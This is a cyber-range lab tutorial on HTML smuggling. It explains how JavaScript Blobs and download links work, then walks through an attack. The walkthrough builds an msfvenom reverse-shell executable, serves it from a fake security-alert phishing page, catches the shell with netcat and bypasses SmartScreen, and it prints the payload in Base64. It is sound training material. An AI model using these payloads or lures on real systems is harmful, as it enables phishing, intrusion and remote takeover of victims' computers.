## **INTRODUCTION**

  
  
HTML smuggling is a sophisticated cyber attack technique that involves embedding malicious HTML or JavaScript code within seemingly harmless documents such as HTML files, web pages, or emails.

The key to HTML smuggling lies in exploiting discrepancies in how different components of a web application interpret HTML tags.

Attackers craft payloads that appear benign to initial security checks but execute malicious actions when interpreted by the victim's system.

By leveraging encoding or obfuscation techniques, such as Base64 encoding or URL encoding, attackers obscure the malicious nature of their payloads, making them harder to detect by security solutions.

This technique can bypass traditional security measures, including file attachment scans and URL filtering, as security solutions may not fully understand the context in which HTML tags are used, creating blind spots that attackers exploit.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for web shell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.99|rangeadmin|password_CR1|
|Windows|192.168.125.100|rangeadmin|password_CR1|

For VPN access steps see the Rules section.

## **HOW DOES HTML SMUGGLING WORK?**

  
  
HTML Smuggling employs the capabilities of HTML5 and JavaScript to dynamically generate a binary blob (Binary Large Object) by encapsulating the malicious payload.

By utilizing HTML5 APIs, this blob is constructed within the user's browser environment and subsequently converted into a downloadable file.

The attack vector often originates from either a phishing email or a compromised website, housing seemingly innocuous JavaScript code.

Upon user interaction with this code, the smuggling mechanism is activated, facilitating the automatic or user-initiated download of the malicious file.

### **Key Features of HTML Smuggling Include:**

1. **Dynamic File Creation**:
    
    - HTML smuggling utilizes legitimate HTML5 and JavaScript functionalities to dynamically create and assemble malicious files directly within the user's browser environment.
        
    - This method bypasses traditional file-based security measures by avoiding the transmission of pre-assembled malicious files over the network.
        
2. **Evasion of Network Security**:
    
    - By generating the malicious payload within the user's browser, HTML smuggling evades detection by traditional network-based security solutions.
        
    - Since the payload is not transmitted as a complete file, it can circumvent inspection by network security devices that typically analyze transmitted files for malicious content.
        
3. **Initiation through Phishing or Compromised Websites**:
    
    - HTML smuggling attacks often begin through phishing emails or interactions with compromised websites.
        
    - These initial touchpoints contain seemingly benign JavaScript code, which, upon interaction, triggers the HTML smuggling process, leading to the automatic download or user-initiated retrieval of the malicious payload.
        
4. **Use of Encoding and Obfuscation**:
    
    - Attackers commonly employ encoding and obfuscation techniques, such as Base64 encoding or URL encoding, to conceal the malicious nature of their payloads.
        
    - This makes it more challenging for security solutions to detect and block HTML smuggling attacks, as the encoded payloads may appear benign during initial inspection.
        
5. **Adaptive and Evolving Nature**:
    
    - HTML smuggling techniques continue to evolve as attackers adapt their tactics to bypass detection mechanisms.
        
    - This necessitates continuous monitoring and updates to security measures to mitigate the threat posed by HTML smuggling attacks effectively.
        

## **  
  
IN-DEPTH EXPLORATION OF KEY TECHNIQUES IN HTML SMUGGLING**

### **Leveraging Blob Objects and JavaScript for File Generation**

HTML smuggling thrives on the symbiotic relationship between blob objects and JavaScript.

Blob objects serve as the vessel for housing the malicious payload, while JavaScript acts as the orchestrator, dynamically crafting these blobs within the client's browser environment.

This process enables the creation of downloadable files directly on the client's machine, circumventing traditional server-based controls.

The flexibility of JavaScript allows the generation of diverse blob objects, ranging from simple text files to complex executables, showcasing the versatility inherent in HTML smuggling operations.

### **Data Conversion Methods: Beyond Base64 Encoding**

Central to HTML smuggling is the conversion of binary data into a format interpretable by JavaScript.

While Base64 encoding stands as the most prevalent method, offering a seamless transformation of binary data into ASCII characters, the landscape extends beyond this single technique.

Alternative encoding methods, including binary, hexadecimal, and custom variations, present additional avenues for data conversion tailored to the specific needs of smuggling operations.

This adaptability underscores the sophistication of HTML smuggling techniques, enabling attackers to navigate diverse environments and evade detection more effectively.

### **Harnessing File and URL APIs for File Manipulation**

The integration of file and URL APIs empowers HTML smugglers to exert granular control over file manipulation and distribution processes.

The file API facilitates direct interaction with files on the client's machine, enabling seamless reading and writing operations without server intervention.

Meanwhile, the URL API enables the creation of object URLs, serving as direct conduits to smuggled content.

This strategic utilization of APIs not only bypasses server-based scrutiny but also streamlines the delivery of malicious payloads, maximizing the efficacy of HTML smuggling campaigns.

### **Advanced Tactics: Client-Side Decryption**

Pushing the boundaries of evasion tactics, HTML smuggling embraces client-side decryption as a means of delivering encrypted content to unsuspecting users.

Employing this technique, smugglers encrypt the payload before transmission and leverage client-side scripts to decrypt it upon arrival.

By deferring decryption to the client's browser, attackers obscure the malicious nature of the payload, thwarting traditional detection mechanisms and heightening the sophistication of HTML smuggling endeavors.

### **  
  
Leveraging Blob Objects and Javascript for File Generation**

  
  
**Anchor tags**:

- denoted by the `<a>` element in HTML, serves as a mechanism for defining hyperlinks, enabling navigation between different web resources such as scripts, HTML pages, or downloadable files.
    
- When used in conjunction with the "download" attribute, the `<a>` element facilitates the provision of links to downloadable files.
    
- The "download" attribute allows web developers to specify that the linked resource should be downloaded rather than displayed in the browser.
    
- By including this attribute within an anchor tag such as `<a download="filename.txt" href="path/to/file.txt">Download File</a>` users can initiate the download of the specified file upon clicking the link.
    
- This feature enhances user experience by providing direct access to downloadable content without the need for additional steps or interactions.
    

  
  
**JavaScript Blob:**

- JavaScript Blob objects serve as containers for collections of bytes, effectively storing data in a file-like format within the user's memory.
    
- These blobs replicate the behavior of actual files and can be utilized in various contexts where file-related operations are expected.
    
- By leveraging JavaScript APIs, developers can manipulate blobs similarly to how they would handle traditional file objects, enabling seamless integration with web applications.
    

**Blob:**

- A blob object is simply a group of bytes that holds the data stored in a file. It may seem like a blob is a reference to the actual file but actually, it is not.
    
- It has its size and Multipurpose Internet Mail Extension (MIME) Protocol just like a simple file.
    
- The blob data is stored in the memory or filesystem of a user depending on the browser features and size of the blob.
    
- A simple blob can be used anywhere we wish just like files.
    
- The content of the blob can easily be read as an **ArrayBuffer** object which is used to represent a generic, fixed-length raw binary data buffer.
    
    - This object can only be created with the new keyword.
        
    - If the object is created without the new keyword it will throw a TypeError:
        

```
var abc = new Blob(["Blob Content"], 
    {type: Blob Property containing MIME property})
```

Apart from inserting data directly into Blob, we can also read data from this Blob using the FileReader class:

```

var abc = new Blob(["CYBERRANGES"],  
                {type : "text/plain"}); 
var def = new FileReader(); 
def.addEventListener("loadend", function(e) { 
    document.getElementById("para").innerHTML 
                     = e.srcElement.result; 
}); 
  
def.readAsText(abc); 
```

`var abc = new Blob(["CYBERRANGES"], {type : "text/plain"});`

- This line creates a new Blob object named `abc`.
    
- The Blob constructor takes an array containing the data to be stored in the blob, in this case, the string "CYBERRANGES".
    
- Additionally, the `type` property specifies the MIME type of the blob, which is "text/plain" in this example, indicating that the blob contains plain text.
    

`var def = new FileReader();`

- A new FileReader object named `def` is instantiated.
    
- The FileReader API provides methods for reading the contents of files or blobs asynchronously.
    

```
def.addEventListener("loadend", function(e)
{ document.getElementById("para").innerHTML = e.srcElement.result; 
});
```

- An event listener is added to the FileReader object (`def`) to listen for the "loadend" event, which occurs when the file reading operation is complete.
    
- When the event is triggered, the specified callback function is executed.
    
    - Within the callback function, the result of the file reading operation (`e.srcElement.result`) is accessed and assigned to the innerHTML property of the HTML element with the id "para".
        
- This updates the content of the specified HTML element with the contents of the blob.
    

`def.readAsText(abc);`

- The `readAsText()` method of the FileReader object is called, passing the Blob object `abc` as an argument. This initiates the process of reading the contents of the blob as text.
    
- Once the reading operation is complete, the "loadend" event is triggered, and the specified callback function is executed to handle the retrieved data.
    

**Blob URLs:**

- Just like we have file URLs that refer to some real files in the local filesystem, we also have Blob URLs that refer to the Blob.
    
- Blob URLs are quite similar to any regular URLs and hence can be used almost anywhere just like the general URLs.
    
- A Blob can be easily used as a URL for `<a>`, `<img>` or other tags, to display its contents.
    
- The blob URL pointing towards a blob can be obtained using the createObjectURL object.
    

```

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>HTML Smuggling Example 1</title>
</head>
<body>
    <h1>Welcome to Cyber Ranges</h1>
    <button id="downloadBtn">Download Free Report</button>

    <script>
        document.getElementById('downloadBtn').addEventListener('click', function() {
            // Step 1: Create the payload - a simple text file content
            var payload = "Hello, this is a test file smuggled via HTML.";

            // Step 2: Convert the payload into a Blob
            var blob = new Blob([payload], { type: 'text/plain' });

            // Step 3: Create a URL for the Blob
            var downloadUrl = window.URL.createObjectURL(blob);

            // Step 4: Create an anchor (<a>) element and trigger the download
            var downloadLink = document.createElement('a');
            downloadLink.href = downloadUrl;
            downloadLink.download = 'example.txt';
            document.body.appendChild(downloadLink);
            downloadLink.click();
            document.body.removeChild(downloadLink);
        });
    </script>
</body>
```

Having an idea of how JavaScript blobs work, we can now dive into HTML smuggling attacks to drop malicious files in a victim's machine.

### **HTML Smuggling Attack Lab Setup**

  
  
To begin, in HTML5, when we desire a user to retrieve a file located on our server, we can accomplish this task by employing the anchor tag.

```

<a href=”/payload.exe” download=”payload.exe”>Download Here</a>
```

Once the Kali machine is launched, Open the terminal.

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/ef7b1085_2024-05-21_19-22.png)

1. Generate a payload using the `msfvenom` tool from the provided Kali Linux and transfer it to our Apache webroot directory.

```

msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.125.99 LPORT=1234 -f exe > payload.exe 

sudo cp payload.exe /var/www/html
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/d94103f3_htmlsmuggle.png)

- In this context, the anchor tag acts as a hyperlink, directing the user to the specified file location ("/payload.exe") upon interaction.
    
- The "download" attribute ensures that the file is downloaded by the user rather than displayed in the browser.
    
- Meanwhile, the `msfvenom` tool is utilized to craft a payload `(payload.exe)` tailored to our specifications, which is subsequently transferred to the designated directory (/var/www/html) within our server's file system.
    

  
  
  
  
2. Next, we proceed to create a straightforward index.html file that incorporates the download tag. In practical scenarios, this HTML page would mimic a legitimate-looking phishing page designed to deceive users.

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>System Security Alert</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f5f5f5;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            flex-direction: column;
        }
        h1 {
            color: #333;
        }
        p {
            color: #666;
            max-width: 500px;
            text-align: center;
            margin: 20px 0;
        }
        a {
            background-color: #007bff;
            color: #fff;
            padding: 10px 20px;
            border-radius: 5px;
            text-decoration: none;
            transition: background-color 0.3s ease;
        }
        a:hover {
            background-color: #0056b3;
        }
    </style>
</head>
<body>
    <h1>System Security Alert</h1>
    <p>Attention: Our security systems have detected malware on your system, preventing access to certain pages. To ensure the safety of your device and regain access, please download and scan the following file:</p>
    <a href="/payload.exe" download="payload.exe">Download Scanner</a>
</body>
</html>
```

- Within this HTML document, we have structured a basic common malware alert page interface. The <h1> tag presents a prominent heading, "System Security Alert," notifying users of detected malware on their system.
    
- The message emphasizes the urgency of the situation and prompts users to take action by downloading and scanning a file with a suggested scanner tool.
    
- The link has been labeled "Download Scanner" to indicate its purpose clearly.
    
- Crucially, the anchor tag (<a>) is utilized to construct a clickable hyperlink labeled "Download scanner."
    
    - When clicked, this hyperlink directs users to the specified file location ("/payload.exe") for download.
        
    - The "download" attribute ensures the file is saved locally with the filename "payload.exe."
        

>   
>   
> **_TIP_**_: Get creative with the file names._

  
  
3. We copy this into the Apache webroot and start the Apache server.  
  

```
nano index.html
sudo cp index.html /var/www/html
cd /var/www/html
ls
sudo service apache2 start
```

  
  
To deploy the HTML file onto the Apache web server, we edit the file by coping the above HTML page into a file `nano index.html` , Once the file is saved, copy it to the webroot directory `sudo cp index.html /var/www/html,` navigate to the directory to confirm the file is saved`cd /var/www/html` and finally start the Apache service `sudo service apache2 start`

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/74f505f9_copyfile.png)

4. Open Netcat from your Kali machine to listen to the payload.

```
nc  -nlvp 1234
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/2bc50983_nc.png)

5. Launch the Windows machine provided and open Chrome to download the payload and then install it.

```
http://192.168.125.99/
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/018a26d2_download.png)

  
  
6. Once the installation is done, we instantly get a shell.

> The SmartScreen pop-up might take a few seconds to load. Kindly be patient.
> 
> **TIP**: Click on **More info**, then choose the **Run anyway** option.
> 
> ![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/d96980c8_malicious.png)

```
whoami
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/f4c7e765_shell.png)

7. Finally, delete the index.html file before moving to the next scenario.  
  

```
cd /var/www/html
ls
sudo rm index.html
sudo rm payload.exe
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/5e391cf5_pongping.png)

### **Using Javascript Blobs to Smuggle HTML Binaries  
  
**

JavaScript blobs enable the covert transmission of HTML content through the manipulation of binary data. By utilizing Blob objects, JavaScript can dynamically construct and transmit HTML code within the user's browser environment.

This technique, known as HTML smuggling, bypasses traditional network security measures, as the malicious payload is assembled directly within the client's browser.

Through encoding and obfuscation methods, such as Base64 encoding, the HTML content can be disguised, allowing it to evade detection by security solutions.

Ultimately, JavaScript blobs serve as a conduit for the surreptitious transmission of HTML content, enabling the stealthy delivery of malicious payloads.  
  
When executed, accessing the website triggers an immediate download of a file, leveraging JavaScript Blob objects.

Initially, a payload named "payload.exe" is created, and then encoded in Base64 to ensure compatibility and prevent potential data loss.

This encoding process is facilitated using the base64 utility available in Kali Linux.  
  
  
  
  
  
1. Back to our Kali machine and the previously generated file payload.exe.

```
cat payload.exe| base64
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/65693bff_exe.png)

```
TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAyAAAAA4fug4AtAnNIbgBTM0hVGhpcyBwcm9ncmFtIGNhbm5vdCBiZSBydW4gaW4gRE9TIG1vZGUuDQ0KJAAAAAAAAAA5JBHdfUV/jn1Ff459RX+OWoMEjn5Ff459RX6Of0V/jnQ96o58RX+OdD3ujnxFf45SaWNofUV/jgAAAAAAAAAAAAAAAAAAAABQRQAAZIYDAH08xksAAAAAAAAAAPAAIwALAgEAADAAAAAQAAAAAAAAAEAAAAAQAAAAAABAAQAAAAAQAAAAAgAABAAAAAAAAAAEAAAAAAAAAEhCAABIAgAAvjgAAAIAAIAAABAAAAAAAAAQAAAAAAAAAAAQAAAAAAAAEAAAAAAAAAAAAAAQAAAAAAAAAAAAAADQQQAAbAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEBCAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADAAABgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAudGV4dAAAAE4QAAAAEAAAABIAAAAEAAAAAAAAAAAAAAAAAAAgAABgLnJkYXRhAACEAAAAADAAAAACAAAAFgAAAAAAAAAAAAAAAAAAQAAAQC5jY3ptAAAASAIAAABAAAAABAAAABgAAAAAAAAAAAAAAAAAACAAAOAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEiD7ChJx8FAAAAAScfAADAAAEjHwgAQAABIM8noJxAAAEjHwQAQAABIvkEQAEABAAAASIv486T/0EgzyegBEAAAUEFZTE9BRDoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAMz/JcAPAAD/JbIPAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB5CAAAAAAAALkIAAAAAAAAAAAAAAAAAAEAwAAAAAAAAAAAAAHYwAAAAMAAAAAAAAAAAAAAAAAAAAAAAAAAAAABmMAAAAAAAAFgwAAAAAAAAAAAAAAAAAAAFAUV4aXRQcm9jZXNzAFgEVmlydHVhbEFsbG9jAABLRVJORUwzMi5kbGwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA